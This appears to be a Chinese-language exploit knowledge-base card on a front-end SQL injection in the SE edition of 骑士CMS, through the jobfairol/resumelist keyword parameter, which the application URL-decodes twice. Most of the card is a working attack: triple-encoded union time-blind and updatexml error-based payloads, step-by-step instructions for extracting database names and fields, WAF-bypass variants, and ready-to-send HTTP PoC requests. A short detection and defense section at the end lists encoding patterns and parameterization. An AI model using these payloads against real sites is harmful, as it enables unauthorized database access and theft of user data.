---
id: web-generic-sqli-qishicms-jobfairol-resumelist-keyword-double-urldecode
title: 骑士CMS人才系统 SE 版前台 SQL 注入：jobfairol/resumelist 的 keyword 双重 URL 解码后进入 MATCH AGAINST 布尔模式，union sleep 时间盲注与 updatexml 报错回显
type: scenario
domain: web
path: web/generic/sqli
technique: qishicms-jobfairol-keyword-double-urldecode-fulltext-sqli
tags:
- php
- sqli
- cms
- double-url-decode
- fulltext
- boolean-mode
- time-blind
- error-based
cve: []
severity: high
confidence: high
affected_versions: 骑士CMS人才系统 SE 版（原文明确仅影响该版本）
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V879
  verified_at: '2026-11-16T22:53:06+08:00'
  notes: 已对照原文与27张图（本卡涉图01-06）核对：resumelist 双重 urldecode（图01）、join/order/page/column（图02）、column→getPdo（图03）、实际 SQL MATCH AGAINST ('123'))/**/union/**/select(sleep(5))#'（图04）、updatexml 回显 ~root@localhost~（图05）均一致；v1_0/home/jobfairol 同方法、SE 版仅影响该版本与原文一致。修正解码链表述：payload 为 HTTP 解码一次+应用内两次 urldecode（%252527→%2527→%27→'），原文'经两次解码'未计 HTTP 层；staging 与 knowledge 同步。affected_versions 已按原文'仅影响SE版'标注。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-qishicms-jobfairol-resumelist-keyword-double-urldecode/
draft: false
kb_aliases:
- 骑士CMS SQL注入
- jobfairol 注入
- keyword 双重解码注入
- MATCH AGAINST 布尔模式注入
- 74cms 注入
---

## 一句话结论

骑士CMS人才系统 SE 版 `/application/index/controller/jobfairol.php` 的 `resumelist` 方法对 `keyword` 执行两次 `urldecode`（`urldecode(urldecode($keyword))`）后才拼进 `MATCH(intention_jobs) AGAINST('...' IN BOOLEAN MODE)` 查询，攻击者用三层编码 `%252527` 绕过 WAF/预处理（HTTP 层解码一次、应用内再解两次：`%252527`→`%2527`→`%27`→`'`，`%252523` 同理变 `#`），以 `'))/**/union/**/select(sleep(5))` 闭合原查询并走 union 时间盲注，或在报错开启时用 `updatexml` 直接回显数据。

## 原理

- **双重解码差异**：输入先 `trim`，随后 `$keyword = urldecode(urldecode($keyword))`。URL 里写三层编码 `%252527`：HTTP 层解码一次得到 `%2527`，应用内两次 urldecode 依次得到 `%27`、`'`；按单次解码检查的 WAF/预处理看到的是 `%27`（或 `%2527`）这类无引号文本，应用程序最终拼进 SQL 的却是真正的单引号。这是“编码层与业务解码层不一致”的经典绕过。
- **注入上下文**：`resumelist()` 先构造 `JobfairOnlineParticipate` 查询（`jobfair_id/utype/audit` 条件），`join` `resume_search_key`/`resume_search_rtime`，把 keyword 放进 `where("MATCH (intention_jobs) AGAINST ('$keyword' IN BOOLEAN MODE)")`，再 `order('b.refreshtime desc')->page(...)->column('b.id')`；`column` 最终 `getPdo()`/`builder->select` 生成并执行 SQL。
- **实际生成的 SQL**（原文调试）：`... AND ( MATCH (intention_jobs) AGAINST ('123'))/**/union/**/select(sleep(5))#' IN BOOLEAN MODE) ORDER BY ...` —— `'` 闭合字符串，`)` 闭合 MATCH/括号，`#` 注释掉尾部的 `' IN BOOLEAN MODE)`，union 注入生效。
- **时间盲注**：`union select(sleep(5))` 使页面延迟，可用于布尔/时间推断；**报错注入**：`union select(updatexml(1,concat(0x7e,(select(user())),0x7e),1))` 在开启报错时回显 `~root@localhost~`（原文截图）。
- 同一方法在 `v1_0/controller/home/jobfairol.php` 也存在，说明多套入口共用同一注入逻辑。

## 触发条件

- 目标为骑士CMS人才系统 SE 版（原文明确仅影响 SE 版），存在可访问的招聘会简历列表入口（`?s=index/jobfairol/resumelist` 或 `?s=v1_0/home/jobfairol/resumelist`）。
- 后端 MySQL 且目标表存在 `intention_jobs` 全文索引（MATCH AGAINST 语法可用）；keyword 未经参数化、执行两次 urldecode。
- 时间盲注需页面响应可测；报错注入需详细错误回显开启。
- 攻击者可直接发送原始 HTTP 请求（Burp/HackBar），自行控制双重编码。

## 利用步骤

1. 访问 `/?s=index/jobfairol/resumelist&jobfair_id=1&keyword=123` 确认入口与参数。
2. 发送时间盲注 payload：`keyword=123%252527))/**/union/**/select(sleep(5))%252523`，观察响应延迟（`%252527` 经 HTTP 解码一次 + 应用内两次 urldecode 变为 `'`，`%252523` 变为 `#`）。
3. 报错变体：`keyword=123%252527))/**/union/**/select(updatexml(1,concat(0x7e,(select(user())),0x7e),1))%252523`，从错误回显读取数据。
4. 依回显/延迟逐段取库名、表名、字段；SE 版不同入口（`v1_0/home/jobfairol/resumelist`）同样适用。
5. 若 `sleep` 被禁用可换布尔条件或其它延时函数。

## PoC

```http
GET /?s=index/jobfairol/resumelist&jobfair_id=1&keyword=123%252527))/**/union/**/select(sleep(5))%252523 HTTP/1.1
Host: target

GET /?s=v1_0/home/jobfairol/resumelist&jobfair_id=1&keyword=123%252527))/**/union/**/select(updatexml(1,concat(0x7e,(select(user())),0x7e),1))%252523 HTTP/1.1
Host: target
```

原文执行到的 SQL（调试断点处）：`SELECT b.id FROM qs_jobfair_online_participate a RIGHT JOIN qs_resume_search_key b ON a.uid=b.uid WHERE ... AND ( MATCH (intention_jobs) AGAINST ('123'))/**/union/**/select(sleep(5))#' IN BOOLEAN MODE) ORDER BY b.refreshtime DESC LIMIT 0,10`。

## 变体与关联

- [[web-generic-sqli-zentao-search-words-against-like]]：同样把搜索词送进全文/AGAINST 相关查询的注入面，产品与闭合方式不同。
- [[web-generic-sqli-escape-before-urldecode-second-order-encoding]]、[[web-generic-sqli-tongda-oa-2013-ugo-oa-user-double-urlencode-error-injection]]：双重 URL 编码/解码差异类注入，可对照绕过思路。
- 变体：报错/时间盲注可换 union 直接回显（列数匹配时）；`%2527` 可换其它二次解码等价形式；入口可换 `v1_0` 模块。
- 边界：SE 版以外版本无该双重解码逻辑或已参数化；WAF 做二次解码后再检测可拦；MySQL 无全文索引或禁用 sleep/updatexml 时需换通道。

## 检测与防御

- 检测：请求参数出现 `%2525`、%2527 等双重编码特征、`/**/union/**/`、`sleep(`、`updatexml(`、`MATCH ... AGAINST` 上下文；同一接口响应时间异常；SQL 报错回显 XPATH 错误。
- 防御：参数化查询/绑定变量；不要对用户输入做多次 urldecode，统一在入口解码一次并校验；WAF 按解码后的最终语义检测；关闭详细数据库报错；升级 CMS。
